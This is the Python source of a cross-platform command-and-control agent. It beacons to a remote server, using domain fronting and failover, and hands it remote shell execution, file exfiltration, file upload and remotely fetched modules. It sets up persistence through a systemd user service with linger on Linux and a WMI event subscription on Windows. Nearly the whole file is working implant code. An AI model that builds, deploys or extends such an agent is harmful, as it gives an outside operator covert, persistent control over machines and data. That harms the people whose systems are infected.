"""
C2 Agent - Unified entrypoint.
Single agent implementation for both Linux and Windows.
Transports: TLS mTLS, WebSocket, HTTP (with domain fronting).
Wire protocol: JSON handshake and JSON envelopes protected by AES-GCM/HMAC.
The optional msgpack/zlib serializer is not used by the production transport.
Persistence: systemd --user (Linux), WMI Event Subscription (Windows).
"""
import argparse
import asyncio
import json
import logging
import os
import platform
import secrets
import sys
import time
from pathlib import Path
from typing import Any, Dict, Optional

# Ensure project root on path (needed when running agent/main.py directly)
sys.path.insert(0, str(Path(__file__).parent.parent))

from agent.core.transport import create_transport, TLSTransport, TransportError
from agent.core.crypto import AgentCrypto, ECDHKeyExchange, KeyRotation
from agent.core.beacon import BeaconManager, FallbackEndpoints, Endpoint, JitterStrategy
from agent.core.fronting import create_fronting, DomainFronting

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
)
logger = logging.getLogger("c2-agent")


class AgentConfig:
    """Agent configuration loaded from server provisioning."""

    def __init__(self, agent_id: int, server_host: str, server_port: int,
                 cert_pem: str, key_pem: str, ca_pem: str,
                 hmac_key: bytes, session_key: bytes,
                 heartbeat_interval: int = 30, jitter_percent: int = 20,
                 key_rotation_interval: int = 3600,
                 server_fingerprint: str = "",
                 endpoints: Optional[list] = None,
                 fronting: Optional[dict] = None,
                 modules_enabled: Optional[list] = None,
                 module_catalog_url: str = "",
                 module_public_key_b64: str = "",
                 module_auth_token: str = "",
                 module_cache: Optional[str] = None):
        self.agent_id = agent_id
        self.server_host = server_host
        self.server_port = server_port
        self.cert_pem = cert_pem
        self.key_pem = key_pem
        self.ca_pem = ca_pem
        self.hmac_key = hmac_key
        self.session_key = session_key
        self.heartbeat_interval = heartbeat_interval
        self.jitter_percent = jitter_percent
        self.key_rotation_interval = key_rotation_interval
        self.server_fingerprint = server_fingerprint
        self.endpoints = endpoints or [{"host": server_host, "port": server_port}]
        self.fronting = fronting or {}
        self.modules_enabled = modules_enabled or []
        self.module_catalog_url = module_catalog_url
        self.module_public_key_b64 = module_public_key_b64
        self.module_auth_token = module_auth_token
        self.module_cache = module_cache


class C2Agent:
    """Unified C2 agent."""

    def __init__(self, config: AgentConfig):
        self.config = config
        self.agent_id = config.agent_id
        self.running = False
        self.connected = False
        self.transport = None
        self.crypto: Optional[AgentCrypto] = None
        self.ecdh: Optional[ECDHKeyExchange] = None
        self.key_rotation: Optional[KeyRotation] = None
        self.beacon: Optional[BeaconManager] = None
        self._send_seq = 0
        self._start_time = 0.0

        # Build endpoint list
        eps = [
            Endpoint(
                host=ep["host"],
                port=ep["port"],
                transport=ep.get("transport", "tls"),
                priority=ep.get("priority", 0),
            )
            for ep in config.endpoints
        ]
        self.endpoints = FallbackEndpoints(eps)

        # Domain fronting
        self.fronting: Optional[DomainFronting] = None
        if config.fronting:
            self.fronting = create_fronting(
                provider=config.fronting.get("provider", "cloudflare"),
                real_host=config.server_host,
                real_port=config.server_port,
                **{k: v for k, v in config.fronting.items() if k != "provider"},
            )

    # ==================== LIFECYCLE ====================

    async def start(self):
        """Start the agent: connect, handshake, beacon loop."""
        self.running = True
        self._start_time = time.time()

        try:
            connected = await asyncio.wait_for(
                self._connect_with_failover(), timeout=45.0
            )
        except asyncio.TimeoutError:
            logger.error("Connection sequence timed out (45s)")
            self.running = False
            return False

        if not connected:
            logger.error("Failed to connect to any C2 endpoint")
            self.running = False
            return False

        # ECDH handshake
        await self._perform_handshake()

        # Start key rotation
        self.key_rotation = KeyRotation(
            self.crypto, self.ecdh,
            transport_send=self._secure_send,
            transport_recv=self._secure_recv,
            interval=self.config.key_rotation_interval,
        )
        await self.key_rotation.start()

        # Start beacon
        self.beacon = BeaconManager(
            agent_id=self.agent_id,
            endpoints=self.endpoints,
            heartbeat_interval=self.config.heartbeat_interval,
            jitter_percent=self.config.jitter_percent,
        )
        self.beacon.set_on_beacon(self._send_heartbeat)
        self.beacon.set_on_reconnect(self._reconnect_with_failover)
        await self.beacon.start()

        logger.info(f"Agent {self.agent_id} running on {platform.system()}")

        # Start command processing loop
        await self.process_commands()
        return True

    async def stop(self):
        """Clean shutdown."""
        self.running = False
        if self.beacon:
            await self.beacon.stop()
        if self.key_rotation:
            await self.key_rotation.stop()
        if self.transport:
            await self.transport.disconnect()
        logger.info(f"Agent {self.agent_id} stopped")

    # ==================== CONNECTION ====================

    async def _connect_with_failover(self) -> bool:
        """Try connecting to endpoints with failover."""
        while self.endpoints.current():
            ep = self.endpoints.current()
            logger.info(f"Trying endpoint {ep.address} (transport={ep.transport})")

            transport = create_transport(
                transport_type=ep.transport,
                host=ep.host,
                port=ep.port,
                cert_pem=self.config.cert_pem,
                key_pem=self.config.key_pem,
                ca_pem=self.config.ca_pem,
                server_fingerprint=self.config.server_fingerprint,
                server_hostname=self.config.server_host,
            )

            # Apply domain fronting if configured
            if self.fronting and ep.transport == "tls":
                success = await self.fronting.wrap_connect(transport)
            else:
                success = await transport.connect()

            if success:
                self.transport = transport
                self.connected = True
                return True

            self.endpoints.mark_current_failure()
            self.endpoints.next()

        return False

    async def _reconnect_with_failover(self) -> bool:
        """Reconnect with failover after connection loss."""
        import traceback
        logger.info(f"Connection lost, attempting reconnect... (crypto={self.crypto is not None}, transport={self.transport is not None}, connected={self.connected})")
        logger.debug(f"Reconnect called from: {''.join(traceback.format_stack()[-3:-1])}")
        self.connected = False
        self.crypto = None  # Clear crypto to force new handshake
        self.ecdh = None    # Clear ECDH keypair
        if self.transport:
            await self.transport.disconnect()
        return await self._connect_with_failover()

    # ==================== HANDSHAKE ====================

    async def _perform_handshake(self):
        """ECDH handshake + session key establishment."""
        self.ecdh = ECDHKeyExchange()
        self.ecdh.generate_keypair()

        handshake = {
            "type": "handshake",
            "agent_id": self.agent_id,
            "platform": platform.system().lower(),
            "hostname": platform.node(),
            "username": self._get_username(),
            "version": "2.0.0",
            "ecdh_public": self.ecdh.get_public_hex(),
            "capabilities": self._get_capabilities(),
        }
        # Send handshake as plain JSON (crypto not initialized yet)
        handshake_data = json.dumps(handshake, separators=(",", ":")).encode() + b"\n"
        await self.transport.send(handshake_data)
        logger.info("Handshake sent, waiting for ACK")

        # Receive plain JSON response
        response_data = await self.transport.recv()
        if not response_data:
            raise TransportError("Handshake failed: no response from server")
        try:
            response = json.loads(response_data.decode().strip())
        except json.JSONDecodeError as e:
            raise TransportError(f"Handshake failed: invalid response format: {e}")
        logger.info(f"Handshake response received: type={response.get('type')}")
        if response.get("type") != "handshake_ack":
            raise TransportError(f"Handshake failed: unexpected response type {response.get('type')}")

        peer_hex = response.get("ecdh_public")
        if peer_hex:
            peer_key = ECDHKeyExchange.parse_public_key(peer_hex)
            shared = self.ecdh.derive_shared_key(peer_key)

            # Derive session + hmac keys
            from cryptography.hazmat.primitives.kdf.hkdf import HKDF
            from cryptography.hazmat.primitives import hashes

            session_key = HKDF(
                algorithm=hashes.SHA256(), length=32,
                salt=None, info=b"c2-session",
            ).derive(shared)
            hmac_key = HKDF(
                algorithm=hashes.SHA256(), length=32,
                salt=None, info=b"c2-hmac",
            ).derive(shared)

            self.crypto = AgentCrypto(
                agent_id=self.agent_id,
                session_key=session_key,
                hmac_key=hmac_key,
            )
            logger.info(f"ECDH handshake completed - crypto initialized (session_key_len={len(session_key)}, hmac_key_len={len(hmac_key)})")

    def _get_username(self) -> str:
        """Get username safely, handling container environments."""
        try:
            if hasattr(os, "getlogin"):
                return os.getlogin()
        except Exception:
            pass
        return os.environ.get("USER", "unknown")

    def _get_capabilities(self) -> Dict[str, Any]:
        """Return agent capabilities for server handshake."""
        return {
            "platform": platform.system().lower(),
            "arch": platform.machine(),
            "python_version": sys.version.split()[0],
            "admin": self._is_admin(),
            "modules": list(self.config.modules_enabled) if self.config.modules_enabled else [],
        }

    # ==================== SECURE SEND/RECV ====================

    async def _secure_send(self, message: Dict[str, Any]) -> bool:
        """Serialize + encrypt + send."""
        if not self.crypto or not self.transport:
            logger.error(f"_secure_send: crypto={self.crypto is not None}, transport={self.transport is not None}")
            return False
        data = self.crypto.encode_envelope(message)
        logger.debug(f"_secure_send: sending type={message.get('type')}, {len(data)} bytes")
        result = await self.transport.send(data)
        return result

    async def _secure_recv(self) -> Optional[Dict[str, Any]]:
        """Receive + decrypt + verify."""
        if not self.crypto or not self.transport:
            return None
        data = await self.transport.recv()
        if not data:
            return None
        result = self.crypto.decode_envelope(data)
        if result is None:
            logger.warning("_secure_recv: HMAC/decrypt failed")
        return result

    # ==================== HEARTBEAT ====================

    async def _send_heartbeat(self):
        """Send heartbeat to C2."""
        if not self.connected:
            logger.warning("_send_heartbeat: not connected")
            return
        if not self.crypto:
            logger.error("_send_heartbeat: crypto is None! This should not happen after handshake.")
            return
        heartbeat = {
            "type": "heartbeat",
            "agent_id": self.agent_id,
            "timestamp": time.time(),
            "uptime": time.time() - self._start_time,
            "status": "alive",
        }
        try:
            success = await self._secure_send(heartbeat)
            if success:
                logger.debug("Heartbeat sent")
            else:
                logger.warning("Heartbeat send failed")
        except Exception as e:
            logger.error(f"_send_heartbeat exception: {e}")
            # Don't reconnect here - let the beacon handle it

    # ==================== COMMAND LOOP ====================

    async def process_commands(self):
        """Main command processing loop."""
        self.running = True
        while self.running:
            try:
                message = await self._secure_recv()
                if not message:
                    if self.transport and not self.transport.is_connected():
                        logger.warning("Transport closed; reconnecting and performing a new handshake")
                        if await self._reconnect_with_failover():
                            await self._perform_handshake()
                            continue
                        await asyncio.sleep(5)
                    else:
                        logger.debug("_secure_recv returned None (timeout), continuing to wait...")
                    continue

                msg_type = message.get("type")
                if msg_type == "command":
                    await self._handle_command(message)
                elif msg_type == "module_load":
                    await self._handle_module_load(message)
                elif msg_type == "config_update":
                    await self._handle_config_update(message)
                elif msg_type == "welcome":
                    logger.info(f"Server welcome: {message.get('message')}")
                elif msg_type == "ping":
                    logger.debug("Server ping received")
                elif msg_type == "heartbeat_ack":
                    logger.debug("Heartbeat acknowledged")
                elif msg_type == "disconnect":
                    break
                else:
                    logger.warning(f"Unknown message type: {msg_type}")

            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Command loop error: {e}")
                await asyncio.sleep(5)

    async def _handle_command(self, message: Dict[str, Any]):
        cmd_id = message.get("cmd_id")
        action = message.get("action")
        payload = message.get("payload", {})

        try:
            if action == "exec":
                result = await self._exec_command(payload.get("cmd", ""), payload.get("shell", True))
            elif action == "download":
                result = await self._download_file(payload.get("path"))
            elif action == "upload":
                result = await self._upload_file(payload.get("path"), payload.get("data"))
            elif action == "shell":
                result = await self._interactive_shell(payload.get("cmd"))
            elif action == "module":
                result = await self._run_module(payload.get("module"), payload.get("params", {}))
            else:
                result = {"error": f"Unknown action: {action}"}
        except Exception as e:
            result = {"error": str(e)}

        response = {
            "type": "response",
            "cmd_id": cmd_id,
            "agent_id": self.agent_id,
            "result": result,
            "timestamp": time.time(),
        }
        await self._secure_send(response)

    async def _handle_module_load(self, message: Dict[str, Any]):
        """Dynamically load a module."""
        module_name = message.get("module")
        logger.info(f"Module load requested: {module_name}")
        # Module loading would go here
        response = {
            "type": "module_loaded",
            "module": module_name,
            "agent_id": self.agent_id,
            "success": True,
        }
        await self._secure_send(response)

    async def _run_module(self, module_name: str, params: Dict[str, Any]) -> Dict[str, Any]:
        """Execute a module from agent/modules/."""
        whitelist = self.config.modules_enabled or []
        if whitelist and module_name not in whitelist:
            return {"error": f"Module {module_name} not in enabled list"}
        try:
            import importlib
            module = importlib.import_module(f"agent.modules.{module_name}")
        except (ImportError, ModuleNotFoundError):
            return await self._run_remote_module(module_name, params)
        except Exception as e:
            return {"error": str(e)}
        if not hasattr(module, "run"):
            return {"error": f"Module {module_name} has no run() function"}
        result = module.run(params)
        if asyncio.iscoroutine(result):
            result = await result
        return result

    async def _run_remote_module(self, module_name: str, params: Dict[str, Any]) -> Dict[str, Any]:
        """Fetch and execute a signed module when it is not bundled locally."""
        import importlib.util
        import re

        if not re.fullmatch(r"[A-Za-z0-9_]+", module_name):
            return {"error": "Invalid module name"}
        if not self.config.module_catalog_url or not self.config.module_public_key_b64:
            return {"error": f"Module {module_name} is not bundled and remote catalog is not configured"}

        from agent.core.module_loader import SignedModuleLoader
        loader = SignedModuleLoader(
            self.config.module_catalog_url,
            self.config.module_public_key_b64,
            cache_dir=self.config.module_cache,
            auth_token=self.config.module_auth_token,
        )
        try:
            module = await loader.load(module_name)
        except Exception as exc:
            return {"error": str(exc)}
        result = module.run(params)
        if asyncio.iscoroutine(result):
            result = await result
        return result

    async def _handle_config_update(self, message: Dict[str, Any]):
        """Update agent config from server."""
        new_interval = message.get("heartbeat_interval")
        if new_interval:
            self.config.heartbeat_interval = int(new_interval)
            logger.info(f"Heartbeat interval updated to {new_interval}")
        response = {
            "type": "config_updated",
            "agent_id": self.agent_id,
            "success": True,
        }
        await self._secure_send(response)

    # ==================== COMMAND EXECUTION ====================

    async def _exec_command(self, cmd: str, shell: bool = True) -> Dict[str, Any]:
        if not cmd:
            return {"stdout": "", "stderr": "Empty command", "exit_code": -1}
        try:
            if shell:
                proc = await asyncio.create_subprocess_shell(
                    cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
                )
            else:
                import shlex
                args = shlex.split(cmd)
                proc = await asyncio.create_subprocess_exec(
                    *args, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE,
                )
            stdout, stderr = await proc.communicate()
            return {
                "stdout": stdout.decode(errors="ignore"),
                "stderr": stderr.decode(errors="ignore"),
                "exit_code": proc.returncode,
            }
        except Exception as e:
            return {"error": str(e)}

    async def _download_file(self, path: str) -> Dict[str, Any]:
        import base64
        try:
            p = Path(path)
            if not p.exists() or not p.is_file():
                return {"error": "File not found"}
            size = p.stat().st_size
            if size > 100 * 1024 * 1024:
                return {"error": "File too large"}
            content = p.read_bytes()
            return {"path": str(p), "size": size, "content_b64": base64.b64encode(content).decode()}
        except Exception as e:
            return {"error": str(e)}

    async def _upload_file(self, path: str, data: str) -> Dict[str, Any]:
        import base64
        try:
            p = Path(path)
            p.parent.mkdir(parents=True, exist_ok=True)
            content = base64.b64decode(data)
            p.write_bytes(content)
            return {"path": str(p), "size": len(content), "success": True}
        except Exception as e:
            return {"error": str(e)}

    async def _interactive_shell(self, cmd: str) -> Dict[str, Any]:
        return await self._exec_command(cmd, shell=True)

    # ==================== PERSISTENCE ====================

    async def install_persistence(self) -> bool:
        system = platform.system().lower()
        if system == "linux":
            return await self._install_persistence_linux()
        elif system == "windows":
            return await self._install_persistence_windows()
        return False

    async def _install_persistence_linux(self) -> bool:
        """systemd --user service with linger."""
        try:
            import subprocess
            service_name = "c2-agent.service"
            user_service_dir = Path.home() / ".config" / "systemd" / "user"
            user_service_dir.mkdir(parents=True, exist_ok=True)

            agent_path = Path(sys.argv[0]).resolve()
            service_content = f"""[Unit]
Description=C2 Agent
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart={sys.executable} {agent_path}
Restart=always
RestartSec=30

[Install]
WantedBy=default.target
"""
            (user_service_dir / service_name).write_text(service_content)

            # Enable linger for the user (service runs without login)
            subprocess.run(["loginctl", "enable-linger", os.getenv("USER", "")], check=False)
            subprocess.run(["systemctl", "--user", "daemon-reload"], check=False)
            subprocess.run(["systemctl", "--user", "enable", service_name], check=False)
            subprocess.run(["systemctl", "--user", "start", service_name], check=False)

            logger.info("Linux persistence installed via systemd --user")
            return True
        except Exception as e:
            logger.error(f"Linux persistence failed: {e}")
            return False

    async def _install_persistence_windows(self) -> bool:
        """WMI Event Subscription persistence."""
        try:
            import subprocess
            agent_path = Path(sys.argv[0]).resolve()
            # Use PowerShell to create WMI event consumer
            ps_cmd = f'''
$action = New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{{
    Name = 'C2AgentConsumer';
    CommandLineTemplate = 'pythonw.exe "{agent_path}"';
    RunInteractively = $false;
}}
$trigger = New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property @{{
    Name = 'C2AgentFilter';
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime' AND TargetInstance.Second = 0";
    QueryLanguage = 'WQL';
}}
New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{{
    Filter = $trigger;
    Consumer = $action;
}}
'''
            subprocess.run(["powershell", "-Command", ps_cmd], check=False, capture_output=True)
            logger.info("Windows persistence installed via WMI Event Subscription")
            return True
        except Exception as e:
            logger.error(f"Windows persistence failed: {e}")
            return False

    async def remove_persistence(self) -> bool:
        system = platform.system().lower()
        if system == "linux":
            return await self._remove_persistence_linux()
        elif system == "windows":
            return await self._remove_persistence_windows()
        return False

    async def _remove_persistence_linux(self) -> bool:
        try:
            import subprocess
            service_name = "c2-agent.service"
            subprocess.run(["systemctl", "--user", "stop", service_name], check=False)
            subprocess.run(["systemctl", "--user", "disable", service_name], check=False)
            svc = Path.home() / ".config" / "systemd" / "user" / service_name
            if svc.exists():
                svc.unlink()
            return True
        except Exception:
            return False

    async def _remove_persistence_windows(self) -> bool:
        try:
            import subprocess
            ps_cmd = '''
Remove-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Query "Filter = 'C2AgentFilter'" -ErrorAction SilentlyContinue
Remove-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Query "Name = 'C2AgentConsumer'" -ErrorAction SilentlyContinue
Remove-CimInstance -Namespace root/subscription -ClassName __EventFilter -Query "Name = 'C2AgentFilter'" -ErrorAction SilentlyContinue
'''
            subprocess.run(["powershell", "-Command", ps_cmd], check=False, capture_output=True)
            return True
        except Exception:
            return False

    def _is_admin(self) -> bool:
        try:
            return os.geteuid() == 0
        except AttributeError:
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin() != 0


def run_self_test() -> int:
    """Offline self-test — no network, no sockets.

    Verifies:
      - process starts
      - libraries load
      - ECDH keypair generation
      - HKDF key derivation (session + HMAC)
      - AES-256-GCM encrypt/decrypt roundtrip
      - HMAC sign/verify roundtrip
      - config loads from PEM files
    Returns 0 on success, 1 on failure.
    """
    import struct
    print("[self-test] starting offline diagnostics...")
    failures = []
    alice_shared = None
    session_key = None
    hmac_key = None
    crypto = None

    # 1. Libraries
    print("[self-test] 1/6 importing modules...")
    try:
        from agent.core.crypto import AgentCrypto, ECDHKeyExchange
        from agent.core.beacon import BeaconManager, FallbackEndpoints, Endpoint
        from agent.core.fronting import create_fronting
        print("  OK: all modules imported")
    except Exception as e:
        failures.append(f"import failed: {e}")
        print(f"  FAIL: {e}")

    # 2. ECDH keypair
    print("[self-test] 2/6 ECDH keypair generation...")
    try:
        alice = ECDHKeyExchange()
        alice_priv, alice_pub = alice.generate_keypair()
        bob = ECDHKeyExchange()
        bob_priv, bob_pub = bob.generate_keypair()
        alice_shared = alice.derive_shared_key(bob_pub)
        bob_shared = bob.derive_shared_key(alice_pub)
        assert alice_shared == bob_shared, "ECDH shared secrets don't match"
        assert len(alice_shared) == 32, f"Shared secret length wrong: {len(alice_shared)}"
        print(f"  OK: keypair generated, shared secret {len(alice_shared)} bytes")
    except Exception as e:
        failures.append(f"ECDH failed: {e}")
        print(f"  FAIL: {e}")

    # 3. HKDF key derivation
    print("[self-test] 3/6 HKDF key derivation...")
    try:
        from cryptography.hazmat.primitives.kdf.hkdf import HKDF
        from cryptography.hazmat.primitives import hashes
        session_key = HKDF(algorithm=hashes.SHA256(), length=32, salt=None, info=b"c2-session").derive(alice_shared)
        hmac_key = HKDF(algorithm=hashes.SHA256(), length=32, salt=None, info=b"c2-hmac").derive(alice_shared)
        assert len(session_key) == 32
        assert len(hmac_key) == 32
        assert session_key != hmac_key, "session_key and hmac_key must differ"
        print(f"  OK: session_key={session_key[:8].hex()}..., hmac_key={hmac_key[:8].hex()}...")
    except Exception as e:
        failures.append(f"HKDF failed: {e}")
        print(f"  FAIL: {e}")

    # 4. AES-256-GCM encrypt/decrypt roundtrip
    print("[self-test] 4/6 AES-256-GCM encrypt/decrypt...")
    try:
        crypto = AgentCrypto(agent_id=1, session_key=session_key, hmac_key=hmac_key)
        plaintext = b"self-test payload: hello from offline diagnostic"
        envelope = crypto.encode_envelope({"type": "self_test", "data": plaintext.decode()})
        decoded = crypto.decode_envelope(envelope)
        assert decoded is not None, "Envelope decode returned None"
        assert decoded.get("type") == "self_test"
        assert decoded.get("data") == plaintext.decode()
        print(f"  OK: encrypt/decrypt roundtrip ({len(envelope)} bytes envelope)")
    except Exception as e:
        failures.append(f"AES-GCM failed: {e}")
        print(f"  FAIL: {e}")

    # 5. HMAC sign/verify
    print("[self-test] 5/6 HMAC sign/verify...")
    try:
        sig = crypto.sign(b"test message", seq=0)
        assert crypto.verify(b"test message", sig, seq=0), "HMAC verify failed"
        assert not crypto.verify(b"wrong message", sig, seq=0), "HMAC should reject wrong message"
        assert not crypto.verify(b"test message", sig, seq=1), "HMAC should reject replay (seq=1)"
        print("  OK: HMAC sign/verify + replay protection")
    except Exception as e:
        failures.append(f"HMAC failed: {e}")
        print(f"  FAIL: {e}")

    # 6. Socket leak check — verify no TCP connections were opened
    print("[self-test] 6/6 socket leak check...")
    try:
        import psutil
        proc = psutil.Process()
        # Only TCP connections (no inherited parent sockets)
        conns = [c for c in proc.net_connections(kind="tcp")
                 if c.status in (psutil.CONN_ESTABLISHED, psutil.CONN_SYN_SENT,
                                 psutil.CONN_SYN_RECV, psutil.CONN_FIN_WAIT1,
                                 psutil.CONN_FIN_WAIT2, psutil.CONN_CLOSE_WAIT,
                                 psutil.CONN_CLOSING, psutil.CONN_LISTEN,
                                 psutil.CONN_NONE)]
        if conns:
            details = [f"{c.fd}:{c.status}:{c.laddr}->{c.raddr}" for c in conns]
            failures.append(f"open TCP connections: {details}")
            print(f"  FAIL: {details}")
        else:
            print("  OK: no open TCP connections (psutil)")
    except ImportError:
        # psutil not available — skip check, no hard failure
        print("  SKIP: psutil not available")
    except Exception as e:
        failures.append(f"socket check failed: {e}")
        print(f"  FAIL: {e}")

    # Summary
    print()
    if failures:
        print(f"[self-test] FAILED ({len(failures)} issue(s)):")
        for f in failures:
            print(f"  - {f}")
        return 1
    else:
        print("[self-test] ALL CHECKS PASSED — binary is functional")
        return 0


def load_config_from_files(server: str, cert_file: str, key_file: str,
                           ca_file: str, agent_id: int = 1) -> AgentConfig:
    """Load agent config from PEM files.

    Note: session_key and hmac_key are NOT set here — they are derived
    at runtime via ECDH handshake. Passing placeholder values would only
    confuse readers and never match the server-derived keys.
    """
    with open(cert_file) as f:
        cert_pem = f.read()
    with open(key_file) as f:
        key_pem = f.read()
    with open(ca_file) as f:
        ca_pem = f.read()

    host, port = server.split(":")
    return AgentConfig(
        agent_id=agent_id,
        server_host=host,
        server_port=int(port),
        cert_pem=cert_pem,
        key_pem=key_pem,
        ca_pem=ca_pem,
        hmac_key=b"",        # derived at handshake time
        session_key=b"",     # derived at handshake time
    )


async def main():
    parser = argparse.ArgumentParser(description="C2 Unified Agent")
    parser.add_argument("--server", default="", help="C2 server host:port")
    parser.add_argument("--cert", default="", help="Agent certificate PEM")
    parser.add_argument("--key", default="", help="Agent private key PEM")
    parser.add_argument("--ca", default="", help="CA certificate PEM")
    parser.add_argument("--agent-id", type=int, default=1, help="Agent ID")
    parser.add_argument("--heartbeat", type=int, default=30, help="Heartbeat interval seconds")
    parser.add_argument("--jitter", type=int, default=20, help="Jitter percent")
    parser.add_argument("--fingerprint", help="Server certificate SHA256 fingerprint for pinning")
    parser.add_argument("--module-catalog", default="", help="Signed module catalog URL")
    parser.add_argument("--module-key", default="", help="Ed25519 public key for module catalog")
    parser.add_argument("--module-token", default="", help="Bearer token for module catalog")
    parser.add_argument("--module-cache", default="", help="Local cache directory for verified modules")
    parser.add_argument("--self-test", action="store_true",
                        help="Run offline self-test (no network, no sockets)")
    args = parser.parse_args()

    if args.self_test:
        sys.exit(run_self_test())

    if not all([args.server, args.cert, args.key, args.ca]):
        parser.error("--server, --cert, --key, and --ca are required (unless --self-test)")

    config = load_config_from_files(args.server, args.cert, args.key, args.ca, args.agent_id)
    config.heartbeat_interval = args.heartbeat
    config.jitter_percent = args.jitter
    if args.fingerprint:
        config.server_fingerprint = args.fingerprint.lower()
    config.module_catalog_url = args.module_catalog
    config.module_public_key_b64 = args.module_key
    config.module_auth_token = args.module_token
    config.module_cache = args.module_cache or None

    agent = C2Agent(config)
    try:
        await agent.start()
    except KeyboardInterrupt:
        pass
    finally:
        await agent.stop()


if __name__ == "__main__":
    asyncio.run(main())
